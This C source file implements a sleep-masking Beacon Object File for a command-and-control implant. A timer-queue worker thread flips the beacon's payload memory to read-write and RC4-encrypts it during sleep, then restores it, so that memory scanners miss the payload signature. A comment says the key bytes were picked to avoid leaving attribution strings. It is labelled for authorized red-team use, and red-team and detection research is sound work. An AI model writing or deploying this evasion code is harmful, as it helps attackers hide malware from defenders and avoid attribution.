/* sleepmask.c — ADV-1 sleep-mask BOF (Ekko-style timer-queue region masking).
 *
 * Cycle (runs on a timer-queue worker thread; the caller thread parks on an
 * event in ntdll!NtWaitForSingleObject, NOT inside the region):
 *
 *   VirtualProtect(region, RW)  ->  RC4-encrypt (SystemFunction032)
 *     ->  Sleep(ms)             ->  RC4-decrypt (SystemFunction032)
 *     ->  VirtualProtect(region, RX)  ->  SetEvent
 *
 * RC4 is symmetric, so the same key encrypts and decrypts; while the worker
 * sleeps the region holds ciphertext and is RW (not executable), so a memory
 * scanner sweeping for the payload signature over the sleep window sees noise.
 *
 * Two modes (mirrors bof-src/poolexec):
 *   - default (no region arg): SELF-TEST. VirtualAlloc an RX region, stamp a
 *     known pattern, run the mask cycle, and prove (a) the plaintext round-trips,
 *     (b) mid-sleep the bytes were genuinely ciphertext (worker records a
 *     checksum of the encrypted region), and (c) the cycle ran on a distinct
 *     pool/worker thread while the caller was parked — no external memory touched.
 *   - region mode (base,size[,ms]): mask a caller-supplied region (the beacon's
 *     own allocated payload region). base is a hex string ("0x..."), size/ms are
 *     decimal ints. HONEST SCOPE: only that region is masked; the Go runtime
 *     image / stacks / heap are NOT — see bofdefs.h + README.md.
 *
 * Windows-x64 only. AUTHORIZED RED-TEAM USE ONLY.
 */
#include "bofdefs.h"

#ifdef _WIN32

/* 16-byte RC4 key; varied per invocation from GetTickCount so two runs of the
 * same region do not encrypt identically. Random, opaque bytes on purpose:
 * this is a resting-region obfuscation seed (not crypto), and the value must
 * carry no ASCII meaning so it can never surface as an attribution string in
 * the embedding binary's .data. */
static u8 g_key[16] = {
    0xac, 0x7e, 0x26, 0x82, 0x89, 0x95, 0xca, 0xc7,
    0x38, 0xff, 0xcc, 0x66, 0xc5, 0x9d, 0x6c, 0x5c,
};

/* Parameters handed to the worker thread. */
typedef struct {
    PVOID  region;    /* region to mask */
    u32    size;      /* region size in bytes */
    u32    sleepMs;   /* mask/sleep duration */
    HANDLE done;      /* signalled when the cycle completes */
    DWORD  workerTid; /* worker thread id (self-test proof) */
    u32    cipherSum; /* checksum of the region while encrypted (self-test proof) */
    NTSTATUS status;  /* last SystemFunction032 status (0 == success) */
    BOOL   ok;        /* cycle completed without a Win32 failure */
} mask_ctx;

static void rc4_inplace(PVOID buf, u32 len, mask_ctx *ctx) {
    USTRING data = { len, len, buf };
    USTRING key  = { sizeof(g_key), sizeof(g_key), g_key };
    ctx->status = ADVAPI32$SystemFunction032(&data, &key);
}

static u32 checksum(const u8 *p, u32 n) {
    u32 h = 2166136261u; /* FNV-1a */
    for (u32 i = 0; i < n; i++) { h ^= p[i]; h *= 16777619u; }
    return h;
}

/* The mask cycle, executed on a timer-queue worker thread. */
static void mask_worker(PVOID param, BOOLEAN fired) {
    (void)fired;
    mask_ctx *c = (mask_ctx *)param;
    c->workerTid = KERNEL32$GetCurrentThreadId();

    DWORD oldProt = 0;
    if (!KERNEL32$VirtualProtect(c->region, c->size, PAGE_READWRITE, &oldProt)) {
        c->ok = 0;
        KERNEL32$SetEvent(c->done);
        return;
    }

    rc4_inplace(c->region, c->size, c);          /* plaintext -> ciphertext */
    c->cipherSum = checksum((const u8 *)c->region, c->size);
    KERNEL32$Sleep(c->sleepMs);                  /* region sits encrypted + RW */
    rc4_inplace(c->region, c->size, c);          /* ciphertext -> plaintext  */

    DWORD tmp = 0;
    KERNEL32$VirtualProtect(c->region, c->size, PAGE_EXECUTE_READ, &tmp);
    c->ok = (c->status == 0);
    KERNEL32$SetEvent(c->done);
}

/* Run one mask cycle over [region,size) for sleepMs, on a worker thread, while
 * this (caller) thread parks on an event. Returns via the ctx. */
static void run_cycle(mask_ctx *c) {
    /* Vary the key so repeat masks of the same region differ. */
    DWORD t = KERNEL32$GetTickCount();
    g_key[0] ^= (u8)t;
    g_key[7] ^= (u8)(t >> 8);

    c->done = KERNEL32$CreateEventA(0, 1 /*manual*/, 0 /*nonsignaled*/, 0);
    if (!c->done) { c->ok = 0; return; }

    HANDLE queue = KERNEL32$CreateTimerQueue();
    HANDLE timer = 0;
    if (!queue || !KERNEL32$CreateTimerQueueTimer(&timer, queue, mask_worker, c,
                                                  0, 0, WT_EXECUTEONLYONCE)) {
        c->ok = 0;
        if (queue) KERNEL32$DeleteTimerQueueEx(queue, 0);
        KERNEL32$CloseHandle(c->done);
        return;
    }

    /* Park here (ntdll!NtWaitForSingleObject) until the worker finishes the
     * cycle — the caller thread is NOT executing inside the region. */
    KERNEL32$WaitForSingleObject(c->done, WAIT_INFINITE);

    KERNEL32$DeleteTimerQueueEx(queue, 0);
    KERNEL32$CloseHandle(c->done);
}

/* Parse a hex ("0x..." or bare) pointer string into a u64. */
static u64 parse_hex(const char *s) {
    if (!s) return 0;
    u64 v = 0;
    if (s[0] == '0' && (s[1] == 'x' || s[1] == 'X')) s += 2;
    for (; *s; s++) {
        char ch = *s;
        u64 d;
        if (ch >= '0' && ch <= '9') d = (u64)(ch - '0');
        else if (ch >= 'a' && ch <= 'f') d = (u64)(ch - 'a' + 10);
        else if (ch >= 'A' && ch <= 'F') d = (u64)(ch - 'A' + 10);
        else break;
        v = (v << 4) | d;
    }
    return v;
}

void go(char *args, int len) {
    int sleepMs = 0, size = 0;
    char *baseStr = 0;
    int baseLen = 0;

    if (args && len > 0) {
        datap parser;
        BeaconDataParse(&parser, args, len);
        /* Order (packed by the Go wrapper): sleepMs(int), size(int), base(string). */
        sleepMs = BeaconDataInt(&parser);
        size    = BeaconDataInt(&parser);
        baseStr = BeaconDataExtract(&parser, &baseLen);
    }
    if (sleepMs <= 0) sleepMs = 1000;

    DWORD caller = KERNEL32$GetCurrentThreadId();

    /* Region mode: mask the caller-supplied region. */
    if (baseStr && baseLen > 0 && size > 0) {
        u64 addr = parse_hex(baseStr);
        if (!addr) {
            BeaconPrintf(CALLBACK_ERROR, "sleepmask: invalid region base %s", baseStr);
            return;
        }
        mask_ctx c = {0};
        c.region  = (PVOID)addr;
        c.size    = (u32)size;
        c.sleepMs = (u32)sleepMs;
        run_cycle(&c);
        if (!c.ok) {
            BeaconPrintf(CALLBACK_ERROR,
                "sleepmask: cycle failed on region %s (%d bytes) — err=%lu status=0x%lx",
                baseStr, size, KERNEL32$GetLastError(), (unsigned long)c.status);
            return;
        }
        BeaconPrintf(CALLBACK_OUTPUT,
            "sleepmask: masked region %s (%d bytes) for %d ms on worker tid=%lu "
            "(caller tid=%lu); RW+RC4 during sleep, restored RX. HONEST SCOPE: only "
            "this region was masked — the host's other memory (Go runtime image, "
            "stacks, heap) is untouched.",
            baseStr, size, sleepMs, (unsigned long)c.workerTid, (unsigned long)caller);
        return;
    }

    /* Self-test mode: allocate our own RX region, stamp a pattern, mask it, and
     * verify the round-trip + that the mid-sleep bytes were real ciphertext. */
    if (size <= 0) size = 4096;
    u8 *region = (u8 *)KERNEL32$VirtualAlloc(0, (u64)size, MEM_COMMIT_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!region) {
        BeaconPrintf(CALLBACK_ERROR, "sleepmask: VirtualAlloc failed (err=%lu)", KERNEL32$GetLastError());
        return;
    }
    for (int i = 0; i < size; i++) region[i] = (u8)(0xC3 ^ (i & 0xFF)); /* fake payload */
    u32 plainSum = checksum(region, (u32)size);

    /* Start RX so the RW flip in the worker is a real transition. */
    DWORD tmp = 0;
    KERNEL32$VirtualProtect(region, (u64)size, PAGE_EXECUTE_READ, &tmp);

    mask_ctx c = {0};
    c.region  = region;
    c.size    = (u32)size;
    c.sleepMs = (u32)sleepMs;
    run_cycle(&c);

    u32 afterSum = checksum(region, (u32)size);
    KERNEL32$VirtualFree(region, 0, MEM_RELEASE);

    if (!c.ok) {
        BeaconPrintf(CALLBACK_ERROR,
            "sleepmask self-test: cycle failed (err=%lu status=0x%lx)",
            KERNEL32$GetLastError(), (unsigned long)c.status);
        return;
    }
    if (afterSum != plainSum) {
        BeaconPrintf(CALLBACK_ERROR,
            "sleepmask self-test: region did NOT round-trip (plain=0x%08x after=0x%08x)",
            plainSum, afterSum);
        return;
    }
    if (c.cipherSum == plainSum) {
        BeaconPrintf(CALLBACK_ERROR,
            "sleepmask self-test: region was NOT actually encrypted mid-sleep "
            "(cipher checksum == plaintext)");
        return;
    }
    if (c.workerTid == caller) {
        BeaconPrintf(CALLBACK_ERROR,
            "sleepmask self-test: mask ran on the CALLER thread (tid=%lu) — the "
            "region-mask must run on a worker while the caller parks",
            (unsigned long)caller);
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
        "sleepmask self-test OK: %d-byte region RC4-masked for %d ms on worker "
        "tid=%lu (caller tid=%lu parked); plaintext 0x%08x, ciphertext 0x%08x, "
        "restored 0x%08x. Primitive verified — masks ONLY its own region.",
        size, sleepMs, (unsigned long)c.workerTid, (unsigned long)caller,
        plainSum, c.cipherSum, afterSum);
}

#else
void go(char *args, int len) { (void)args; (void)len; }
#endif
